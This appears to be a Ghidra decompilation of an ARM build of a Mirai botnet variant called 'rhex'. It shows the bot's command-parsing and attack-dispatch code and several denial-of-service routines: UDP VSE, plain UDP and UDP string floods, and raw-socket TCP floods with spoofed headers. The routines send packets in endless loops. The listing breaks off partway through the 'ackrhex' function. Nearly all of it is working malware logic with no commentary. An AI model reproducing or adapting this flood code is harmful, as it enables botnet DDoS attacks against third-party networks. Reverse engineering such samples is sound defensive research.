/*
 * Decompilato con Ghidra 11.4.3
 * Programma: mirai_rhex_sdxkzX_arm7
 * Architettura: ARM:LE:32:v8
 * Filtro funzioni: .*
 */

// ---- frame_dummy @ 00008134 ----

void frame_dummy(void)

{
  if (DAT_00008180 != (code *)0x0) {
    (*DAT_00008180)(DAT_00008184,DAT_00008188);
  }
  if ((*DAT_0000818c != 0) && (DAT_00008190 != (code *)0x0)) {
    (*DAT_00008190)();
  }
  return;
}

// ---- attack_get_opt_str @ 000081d0 ----

undefined4 attack_get_opt_str(int param_1,undefined4 *param_2,uint param_3,undefined4 param_4)

{
  undefined4 *puVar1;
  int iVar2;
  
  if (param_1 != 0) {
    if (*(byte *)(param_2 + 1) != param_3) {
      iVar2 = 0;
      puVar1 = param_2 + 2;
      do {
        param_2 = puVar1;
        iVar2 = iVar2 + 1;
        if (param_1 == iVar2) {
          return param_4;
        }
        puVar1 = param_2 + 2;
      } while (*(byte *)(param_2 + 1) != param_3);
    }
    param_4 = *param_2;
  }
  return param_4;
}

// ---- attack_get_opt_ip @ 0000822c ----

in_addr_t attack_get_opt_ip(void)

{
  char *__cp;
  in_addr_t in_r3;
  
  __cp = (char *)attack_get_opt_str();
  if (__cp != (char *)0x0) {
    in_r3 = inet_addr(__cp);
  }
  return in_r3;
}

// ---- attack_get_opt_int @ 00008258 ----

undefined4 attack_get_opt_int(void)

{
  int iVar1;
  undefined4 in_r3;
  
  iVar1 = attack_get_opt_str();
  if (iVar1 != 0) {
    in_r3 = util_atoi();
  }
  return in_r3;
}

// ---- attack_start @ 000082c8 ----

void attack_start(uint param_1,uint param_2,undefined4 param_3,void *param_4,undefined1 param_5,
                 undefined4 param_6)

{
  __pid_t _Var1;
  uint uVar2;
  undefined4 *puVar3;
  
  _Var1 = fork();
  if (0 < _Var1 || _Var1 == -1) {
    return;
  }
  _Var1 = fork();
  if (_Var1 == -1) {
    exit(0);
  }
  if (_Var1 == 0) {
    sleep(param_1);
    _Var1 = getppid();
    kill(_Var1,9);
    exit(0);
  }
  if (*DAT_000083d8 != 0) {
    puVar3 = *(undefined4 **)*DAT_000083dc;
    if (*(byte *)(puVar3 + 1) != param_2) {
      uVar2 = 0;
      do {
        uVar2 = uVar2 + 1;
        if (*DAT_000083d8 == uVar2) goto LAB_00008394;
        puVar3 = (undefined4 *)((int *)*DAT_000083dc)[uVar2];
      } while (*(byte *)(puVar3 + 1) != param_2);
    }
    (*(code *)*puVar3)(param_3,param_4,param_5,param_6);
  }
LAB_00008394:
  sleep(5);
  free_opts(param_6,param_5);
  free(param_4);
  exit(0);
}

// ---- attack_parse @ 000083e0 ----

undefined4 attack_parse(uint *param_1,uint param_2,uint *param_3)

{
  byte bVar1;
  int iVar2;
  byte *pbVar3;
  void *pvVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  byte *pbVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  
  if (3 < param_2) {
    uVar5 = *param_1;
    *param_3 = uVar5 >> 0x18 | (uVar5 & 0xff0000) >> 8 | (uVar5 & 0xff00) << 8 | uVar5 << 0x18;
    if ((param_2 != 4) && (*(char *)(param_3 + 1) = (char)param_1[1], param_2 != 5)) {
      uVar5 = (uint)*(byte *)((int)param_1 + 5);
      *(byte *)((int)param_3 + 5) = *(byte *)((int)param_1 + 5);
      if ((uVar5 != 0) && (param_2 = param_2 - 6, uVar5 * 5 <= param_2)) {
        pvVar4 = calloc(uVar5,0x18);
        param_3[2] = (uint)pvVar4;
        pbVar9 = (byte *)((int)param_1 + 6);
        if (*(char *)((int)param_3 + 5) != '\0') {
          iVar12 = 0;
          iVar11 = 0;
          pbVar3 = (byte *)((int)param_1 + 0xb);
          do {
            pbVar9 = pbVar3;
            *(undefined4 *)((int)pvVar4 + iVar11 + 0x10) = *(undefined4 *)(pbVar9 + -5);
            *(byte *)((int)pvVar4 + iVar11 + 0x14) = pbVar9[-1];
            pvVar4 = (void *)param_3[2];
            *(undefined4 *)((int)pvVar4 + iVar11 + 4) = *(undefined4 *)((int)pvVar4 + iVar11 + 0x10)
            ;
            *(undefined2 *)((int)pvVar4 + iVar11) = 2;
            iVar12 = iVar12 + 1;
            param_2 = param_2 - 5;
            iVar11 = iVar11 + 0x18;
            pbVar3 = pbVar9 + 5;
          } while (iVar12 < (int)(uint)*(byte *)((int)param_3 + 5));
        }
        if (param_2 != 0) {
          bVar1 = *pbVar9;
          *(byte *)(param_3 + 3) = bVar1;
          if (bVar1 != 0) {
            pvVar4 = calloc((uint)bVar1,8);
            param_3[4] = (uint)pvVar4;
            if ((char)param_3[3] != '\0') {
              if ((param_2 != 1) && (*(byte *)((int)pvVar4 + 4) = pbVar9[1], param_2 != 2)) {
                uVar5 = (uint)pbVar9[2];
                iVar11 = param_2 - 3;
                if ((int)uVar5 <= iVar11) {
                  iVar10 = 0;
                  pbVar9 = pbVar9 + 3;
                  iVar12 = iVar10;
                  while( true ) {
                    uVar8 = param_3[4];
                    pvVar4 = calloc(uVar5 + 1,1);
                    uVar7 = param_3[4];
                    *(void **)(iVar12 + uVar8) = pvVar4;
                    util_memcpy(*(undefined4 *)(iVar12 + uVar7),pbVar9,uVar5);
                    iVar10 = iVar10 + 1;
                    iVar12 = iVar10 * 8;
                    if ((int)(uint)(byte)param_3[3] <= iVar10) {
                      return 0;
                    }
                    iVar6 = iVar11 - uVar5;
                    if (iVar6 == 0) break;
                    iVar11 = iVar6 + -2;
                    *(byte *)(param_3[4] + iVar12 + 4) = pbVar9[uVar5];
                    iVar2 = uVar5 + 2;
                    if ((iVar6 == 1) ||
                       (uVar5 = (uint)pbVar9[uVar5 + 1], pbVar9 = pbVar9 + iVar2,
                       iVar11 < (int)uVar5)) break;
                  }
                }
              }
              goto LAB_00008420;
            }
          }
          return 0;
        }
      }
    }
  }
LAB_00008420:
  free((void *)param_3[2]);
  free_opts(param_3[4],(char)param_3[3]);
  return 0xffffffff;
}

// ---- add_attack @ 000085ec ----

void add_attack(undefined1 param_1,undefined4 param_2)

{
  byte bVar1;
  byte *pbVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  void *pvVar5;
  
  puVar4 = (undefined4 *)calloc(1,8);
  puVar3 = DAT_0000864c;
  pbVar2 = DAT_00008648;
  bVar1 = *DAT_00008648;
  pvVar5 = (void *)*DAT_0000864c;
  *(undefined1 *)(puVar4 + 1) = param_1;
  *puVar4 = param_2;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar2;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *puVar3 = pvVar5;
  *pbVar2 = bVar1 + 1;
  return;
}

// ---- attack_init @ 00008650 ----

undefined4 attack_init(void)

{
  add_attack(1,DAT_00008734);
  add_attack(2,DAT_00008738);
  add_attack(3,DAT_0000873c);
  add_attack(4,DAT_00008740);
  add_attack(5,DAT_00008744);
  add_attack(6,DAT_00008748);
  add_attack(7,DAT_0000874c);
  add_attack(8,DAT_00008750);
  add_attack(9,DAT_00008754);
  add_attack(10,DAT_00008758);
  add_attack(0xb,DAT_0000875c);
  add_attack(0xc,DAT_00008760);
  add_attack(0xd,DAT_00008764);
  add_attack(0xe,DAT_00008768);
  add_attack(0xf,DAT_0000876c);
  add_attack(0x10,DAT_00008770);
  add_attack(0x11,DAT_00008774);
  return 1;
}

// ---- attack_method_udpvse @ 00008778 ----

void attack_method_udpvse(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 *puVar1;
  byte bVar2;
  byte bVar3;
  char cVar4;
  undefined2 uVar5;
  void *pvVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  undefined4 uVar10;
  int __fd;
  int iVar11;
  void *pvVar12;
  uint uVar13;
  uint uVar14;
  byte *pbVar15;
  sockaddr *__addr;
  uint local_30;
  int local_2c [2];
  
  pvVar6 = calloc(param_1,4);
  bVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar7 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,0);
  uVar8 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar9 = attack_get_opt_int(param_3,param_4,7,0x6987);
  table_unlock_val(2);
  uVar10 = table_retrieve_val(2,&local_30);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar11 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar11 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          iVar11 = local_2c[0];
          pvVar12 = calloc(0x80,1);
          *(void **)((int)pvVar6 + iVar11 * 4) = pvVar12;
          pbVar15 = *(byte **)((int)pvVar6 + local_2c[0] * 4);
          *pbVar15 = *pbVar15 & 0x4f | 0x40;
          *pbVar15 = *pbVar15 & 0xf5 | 5;
          pbVar15[1] = bVar2;
          iVar11 = local_30 * 0x10000 + 0x200000;
          *(ushort *)(pbVar15 + 2) =
               (ushort)((uint)iVar11 >> 8) | (ushort)(byte)((uint)iVar11 >> 0x18);
          iVar11 = ((local_30 & 0xffff) + 0xc) * 0x10000;
          pbVar15[8] = bVar3;
          pbVar15[9] = 0x11;
          puVar1 = DAT_00008bac;
          if (cVar4 != '\0') {
            pbVar15[6] = 0x40;
            pbVar15[7] = 0;
          }
          *(undefined4 *)(pbVar15 + 0xc) = *puVar1;
          *(undefined4 *)(pbVar15 + 0x10) = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          pbVar15[0x1c] = 0xff;
          pbVar15[0x1d] = 0xff;
          pbVar15[0x1e] = 0xff;
          pbVar15[0x1f] = 0xff;
          *(ushort *)(pbVar15 + 4) =
               (ushort)(((uVar7 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar7 >> 8);
          *(ushort *)(pbVar15 + 0x18) =
               (ushort)((uint)iVar11 >> 8) | (ushort)(byte)((uint)iVar11 >> 0x18);
          *(ushort *)(pbVar15 + 0x16) =
               (ushort)(((uVar9 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar9 >> 8);
          *(ushort *)(pbVar15 + 0x14) =
               (ushort)(((uVar8 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar8 >> 8);
          util_memcpy(pbVar15 + 0x20,uVar10,local_30);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar11 = local_2c[0] * 0x18 + param_2;
            pvVar12 = *(void **)((int)pvVar6 + local_2c[0] * 4);
            if (*(byte *)(iVar11 + 0x14) < 0x20) {
              uVar14 = *(uint *)(iVar11 + 0x10);
              uVar13 = rand_next();
              uVar13 = (uVar14 >> 0x18 | (uVar14 & 0xff0000) >> 8 | (uVar14 & 0xff00) << 8 |
                       uVar14 << 0x18) + (uVar13 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)((int)pvVar12 + 0x10) =
                   uVar13 >> 0x18 | (uVar13 & 0xff0000) >> 8 | (uVar13 & 0xff00) << 8 |
                   uVar13 * 0x1000000;
            }
            if ((uVar7 & 0xffff) == 0xffff) {
              uVar5 = rand_next();
              *(undefined2 *)((int)pvVar12 + 4) = uVar5;
            }
            if ((uVar8 & 0xffff) == 0xffff) {
              uVar5 = rand_next();
              *(undefined2 *)((int)pvVar12 + 0x14) = uVar5;
            }
            if ((uVar9 & 0xffff) == 0xffff) {
              uVar5 = rand_next();
              *(undefined2 *)((int)pvVar12 + 0x16) = uVar5;
            }
            *(undefined2 *)((int)pvVar12 + 10) = 0;
            uVar5 = checksum_generic(pvVar12,0x14);
            *(undefined2 *)((int)pvVar12 + 10) = uVar5;
            *(undefined2 *)((int)pvVar12 + 0x1a) = 0;
            uVar5 = checksum_tcpudp(pvVar12,(int)pvVar12 + 0x14,*(undefined2 *)((int)pvVar12 + 0x18)
                                    ,local_30 + 0xc);
            *(undefined2 *)((int)pvVar12 + 0x1a) = uVar5;
            __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar12 + 0x16);
            sendto(__fd,pvVar12,local_30 + 0x20,0x4000,__addr,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_udpplain @ 00008bb0 ----

void attack_method_udpplain(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  undefined2 uVar3;
  void *pvVar4;
  void *pvVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  void *pvVar9;
  uint extraout_r2;
  uint uVar10;
  sockaddr *__addr;
  size_t sVar11;
  bool bVar12;
  ushort local_44;
  int local_40;
  int local_3c;
  sockaddr local_38;
  
  pvVar4 = calloc(param_1,4);
  pvVar5 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar1 = attack_get_opt_int(param_3,param_4,1,1);
  bVar12 = (uVar6 & 0xffff) != 0xffff;
  uVar10 = extraout_r2;
  if (bVar12) {
    uVar10 = uVar6 & 0xff;
  }
  local_38.sa_data[10] = '\0';
  local_38.sa_data[0xb] = '\0';
  local_38.sa_data[0xc] = '\0';
  local_38.sa_data[0xd] = '\0';
  local_38.sa_family = 0;
  local_38.sa_data[0] = '\0';
  local_38.sa_data[1] = '\0';
  local_38.sa_data[2] = '\0';
  local_38.sa_data[3] = '\0';
  local_38.sa_data[4] = '\0';
  local_38.sa_data[5] = '\0';
  local_38.sa_data[6] = '\0';
  local_38.sa_data[7] = '\0';
  local_38.sa_data[8] = '\0';
  local_38.sa_data[9] = '\0';
  if (bVar12) {
    local_44 = (ushort)(byte)(uVar6 >> 8) | (ushort)(uVar10 << 8);
  }
  else {
    local_44 = rand_next();
  }
  if (param_1 != 0) {
    sVar11 = 0;
    local_40 = 0;
    local_3c = 0;
    do {
      pvVar9 = calloc(0xffff,1);
      *(void **)(local_40 + (int)pvVar4) = pvVar9;
      if (uVar2 == 0xffff) {
        uVar3 = rand_next();
        *(undefined2 *)(param_2 + local_3c + 2) = uVar3;
      }
      else {
        *(ushort *)(param_2 + local_3c + 2) = uVar2 >> 8 | uVar2 << 8;
      }
      __addr = (sockaddr *)(param_2 + local_3c);
      local_3c = local_3c + 0x18;
      iVar8 = socket(2,2,0x11);
      sVar11 = sVar11 + 1;
      *(int *)(local_40 + (int)pvVar5) = iVar8;
      if (iVar8 == -1) {
        return;
      }
      local_38.sa_data[2] = '\0';
      local_38.sa_data[3] = '\0';
      local_38.sa_data[4] = '\0';
      local_38.sa_data[5] = '\0';
      local_38.sa_data._0_2_ = local_44;
      local_38.sa_family = 2;
      bind(iVar8,&local_38,0x10);
      if ((byte)__addr[1].sa_data[2] < 0x20) {
        uVar6._0_2_ = __addr[1].sa_family;
        uVar6._2_1_ = __addr[1].sa_data[0];
        uVar6._3_1_ = __addr[1].sa_data[1];
        uVar10 = rand_next();
        uVar10 = (uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 | uVar6 << 0x18) +
                 (uVar10 >> __addr[1].sa_data[2]);
        *(uint *)(__addr->sa_data + 2) =
             uVar10 >> 0x18 | (uVar10 & 0xff0000) >> 8 | (uVar10 & 0xff00) << 8 | uVar10 * 0x1000000
        ;
      }
      connect(*(int *)(local_40 + (int)pvVar5),__addr,0x10);
      local_40 = local_40 + 4;
    } while (sVar11 != param_1);
  }
  do {
    for (iVar8 = 0; iVar8 < (int)param_1; iVar8 = iVar8 + 1) {
      pvVar9 = *(void **)((int)pvVar4 + iVar8 * 4);
      if (cVar1 != '\0') {
        rand_str(pvVar9,uVar7 & 0xffff);
      }
      send(*(int *)((int)pvVar5 + iVar8 * 4),pvVar9,uVar7 & 0xffff,0x4000);
    }
  } while( true );
}

// ---- attack_method_udpstr @ 00008e2c ----

void attack_method_udpstr(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  undefined2 uVar3;
  undefined2 uVar4;
  void *pvVar5;
  void *pvVar6;
  uint uVar7;
  void *pvVar8;
  int iVar9;
  uint extraout_r2;
  uint uVar10;
  sockaddr *__addr;
  undefined4 *puVar11;
  size_t sVar12;
  int iVar13;
  bool bVar14;
  ushort local_44;
  int local_3c;
  sockaddr local_38;
  
  pvVar5 = calloc(param_1,4);
  pvVar6 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,0,0x1000);
  cVar1 = attack_get_opt_int(param_3,param_4,1,1);
  bVar14 = (uVar7 & 0xffff) != 0xffff;
  uVar10 = extraout_r2;
  if (bVar14) {
    uVar10 = uVar7 & 0xff;
  }
  local_38.sa_data[10] = '\0';
  local_38.sa_data[0xb] = '\0';
  local_38.sa_data[0xc] = '\0';
  local_38.sa_data[0xd] = '\0';
  local_38.sa_family = 0;
  local_38.sa_data[0] = '\0';
  local_38.sa_data[1] = '\0';
  local_38.sa_data[2] = '\0';
  local_38.sa_data[3] = '\0';
  local_38.sa_data[4] = '\0';
  local_38.sa_data[5] = '\0';
  local_38.sa_data[6] = '\0';
  local_38.sa_data[7] = '\0';
  local_38.sa_data[8] = '\0';
  local_38.sa_data[9] = '\0';
  if (bVar14) {
    local_44 = (ushort)(byte)(uVar7 >> 8) | (ushort)(uVar10 << 8);
  }
  else {
    local_44 = rand_next();
  }
  iVar9 = DAT_000090d0;
  if (param_1 != 0) {
    sVar12 = 0;
    iVar13 = 0;
    local_3c = 0;
    do {
      pvVar8 = calloc(0xffff,1);
      *(void **)(local_3c + (int)pvVar5) = pvVar8;
      if (uVar2 == 0xffff) {
        uVar4 = rand_next();
        *(undefined2 *)(param_2 + iVar13 + 2) = uVar4;
      }
      else {
        *(ushort *)(param_2 + iVar13 + 2) = uVar2 >> 8 | uVar2 << 8;
      }
      __addr = (sockaddr *)(param_2 + iVar13);
      iVar9 = socket(2,2,0x11);
      sVar12 = sVar12 + 1;
      iVar13 = iVar13 + 0x18;
      *(int *)(local_3c + (int)pvVar6) = iVar9;
      if (iVar9 == -1) {
        return;
      }
      local_38.sa_data[2] = '\0';
      local_38.sa_data[3] = '\0';
      local_38.sa_data[4] = '\0';
      local_38.sa_data[5] = '\0';
      local_38.sa_data._0_2_ = local_44;
      local_38.sa_family = 2;
      bind(iVar9,&local_38,0x10);
      if ((byte)__addr[1].sa_data[2] < 0x20) {
        uVar7._0_2_ = __addr[1].sa_family;
        uVar7._2_1_ = __addr[1].sa_data[0];
        uVar7._3_1_ = __addr[1].sa_data[1];
        uVar10 = rand_next();
        uVar10 = (uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 | uVar7 << 0x18) +
                 (uVar10 >> __addr[1].sa_data[2]);
        *(uint *)(__addr->sa_data + 2) =
             uVar10 >> 0x18 | (uVar10 & 0xff0000) >> 8 | (uVar10 & 0xff00) << 8 | uVar10 * 0x1000000
        ;
      }
      connect(*(int *)(local_3c + (int)pvVar6),__addr,0x10);
      local_3c = local_3c + 4;
      iVar9 = DAT_000090d0;
    } while (sVar12 != param_1);
  }
  do {
    do {
      uVar10 = 0;
    } while ((int)param_1 < 1);
    do {
      if (cVar1 != '\0') {
        rand_str(*(undefined4 *)((int)pvVar5 + uVar10 * 4),uVar3);
      }
      if (uVar10 < 0x15) {
        puVar11 = (undefined4 *)(uVar10 * 4 + iVar9);
        do {
          iVar13 = uVar10 * 4;
          uVar10 = uVar10 + 1;
          send(*(int *)((int)pvVar6 + iVar13),(void *)*puVar11,0x5b2,0x4000);
          puVar11 = puVar11 + 1;
        } while (uVar10 != 0x15);
        uVar10 = 0x15;
      }
      uVar10 = uVar10 + 1;
    } while ((int)uVar10 < (int)param_1);
  } while( true );
}

// ---- attack_method_hexmas @ 000090d4 ----
void attack_method_hexmas(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  undefined2 uVar10;
  void *pvVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int __fd;
  int iVar18;
  void *pvVar19;
  uint uVar20;
  ushort uVar21;
  undefined4 uVar22;
  byte *pbVar23;
  uint uVar24;
  sockaddr *__addr;
  int local_2c [2];
  
  pvVar11 = calloc(param_1,4);
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar13 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar14 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,1);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,1);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,1);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,1);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,1);
  iVar17 = attack_get_opt_ip(param_3,param_4,0x14,*DAT_00009784);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar18 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar18 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          rand();
          iVar18 = local_2c[0];
          pvVar19 = calloc(0xffff,1);
          *(void **)((int)pvVar11 + iVar18 * 4) = pvVar19;
          pbVar23 = *(byte **)((int)pvVar11 + local_2c[0] * 4);
          *pbVar23 = *pbVar23 & 0x4f | 0x40;
          *pbVar23 = *pbVar23 & 0xf5 | 5;
          pbVar23[1] = bVar1;
          pbVar23[8] = bVar2;
          pbVar23[2] = 0;
          pbVar23[3] = 0x3c;
          uVar21 = (ushort)bVar2;
          if (cVar3 != '\0') {
            uVar21 = 0x40;
          }
          pbVar23[9] = 6;
          if (cVar3 != '\0') {
            *(ushort *)(pbVar23 + 6) = uVar21;
          }
          *(int *)(pbVar23 + 0xc) = iVar17;
          uVar22 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar23 + 4) = (ushort)(byte)(uVar12 >> 8) | (ushort)((uVar12 & 0xff) << 8);
          *(undefined4 *)(pbVar23 + 0x10) = uVar22;
          *(ushort *)(pbVar23 + 0x14) =
               (ushort)(((uVar13 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          pbVar23[0x20] = pbVar23[0x20] & 0xaf | 0xa0;
          pbVar23[0x21] = pbVar23[0x21] & 0xdf | (bVar4 & 1) << 5;
          *(uint *)(pbVar23 + 0x18) =
               (uint)(iVar15 << 0x18) >> 0x10 | (uint)(iVar15 << 0x10) >> 0x18;
          pbVar23[0x21] = pbVar23[0x21] & 0xef | (bVar5 & 1) << 4;
          *(ushort *)(pbVar23 + 0x16) =
               (ushort)(((uVar14 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
          pbVar23[0x21] = pbVar23[0x21] & 0xf7 | (bVar6 & 1) << 3;
          pbVar23[0x21] = pbVar23[0x21] & 0xfb | (bVar7 & 1) << 2;
          pbVar23[0x21] = pbVar23[0x21] & 0xfd | (bVar8 & 1) << 1;
          pbVar23[0x21] = bVar9 & 1 | pbVar23[0x21] & 0xfe;
          pbVar23[0x28] = 2;
          pbVar23[0x29] = 4;
          uVar20 = rand_next();
          iVar18 = ((uVar20 & 0xf) + 0x578) * 0x10000;
          *(ushort *)(pbVar23 + 0x2a) =
               (ushort)((uint)iVar18 >> 8) | (ushort)(byte)((uint)iVar18 >> 0x18);
          pbVar23[0x2c] = 4;
          pbVar23[0x2e] = 8;
          pbVar23[0x2f] = 10;
          pbVar23[0x2d] = 2;
          uVar22 = rand_next();
          pbVar23[0x3b] = 6;
          *(undefined4 *)(pbVar23 + 0x30) = uVar22;
          pbVar23[0x34] = 0;
          pbVar23[0x35] = 0;
          pbVar23[0x36] = 0;
          pbVar23[0x37] = 0;
          pbVar23[0x38] = 1;
          pbVar23[0x3a] = 3;
          pbVar23[0x39] = 3;
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar18 = local_2c[0] * 0x18 + param_2;
            pvVar19 = *(void **)((int)pvVar11 + local_2c[0] * 4);
            if (*(byte *)(iVar18 + 0x14) < 0x20) {
              uVar24 = *(uint *)(iVar18 + 0x10);
              uVar20 = rand_next();
              uVar20 = (uVar24 >> 0x18 | (uVar24 & 0xff0000) >> 8 | (uVar24 & 0xff00) << 8 |
                       uVar24 << 0x18) + (uVar20 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)((int)pvVar19 + 0x10) =
                   uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                   uVar20 * 0x1000000;
            }
            if (iVar17 == -1) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0xc) = uVar22;
            }
            if ((uVar12 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 4) = uVar10;
            }
            if ((uVar13 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x14) = uVar10;
            }
            if ((uVar14 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x16) = uVar10;
            }
            if (iVar15 == 0xffff) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0x18) = uVar22;
            }
            if (iVar16 == 0xffff) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0x1c) = uVar22;
            }
            if (bVar4 != 0) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x26) = uVar10;
            }
            *(undefined2 *)((int)pvVar19 + 10) = 0;
            uVar10 = checksum_generic(pvVar19,0x14);
            *(undefined2 *)((int)pvVar19 + 10) = uVar10;
            *(undefined2 *)((int)pvVar19 + 0x24) = 0;
            uVar10 = checksum_tcpudp(pvVar19,(int)pvVar19 + 0x14,0x2800,0x28);
            *(undefined2 *)((int)pvVar19 + 0x24) = uVar10;
            __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar19 + 0x16);
            sendto(__fd,pvVar19,0x3c,0x4000,__addr,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_ackrhex @ 00009788 ----
void attack_method_ackrhex(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  undefined2 uVar10;
  void *pvVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int __fd;
  int iVar18;
  void *pvVar19;
  uint uVar20;
  ushort uVar21;
  undefined4 uVar22;
  byte *pbVar23;
  uint uVar24;
  sockaddr *__addr;
  int local_2c [2];
  
  pvVar11 = calloc(param_1,4);
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar13 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar14 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar17 = attack_get_opt_ip(param_3,param_4,0x14,*DAT_00009e38);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar18 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar18 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          rand();
          iVar18 = local_2c[0];
          pvVar19 = calloc(0xffff,1);
          *(void **)((int)pvVar11 + iVar18 * 4) = pvVar19;
          pbVar23 = *(byte **)((int)pvVar11 + local_2c[0] * 4);
          *pbVar23 = *pbVar23 & 0x4f | 0x40;
          *pbVar23 = *pbVar23 & 0xf5 | 5;
          pbVar23[1] = bVar1;
          pbVar23[8] = bVar2;
          pbVar23[2] = 0;
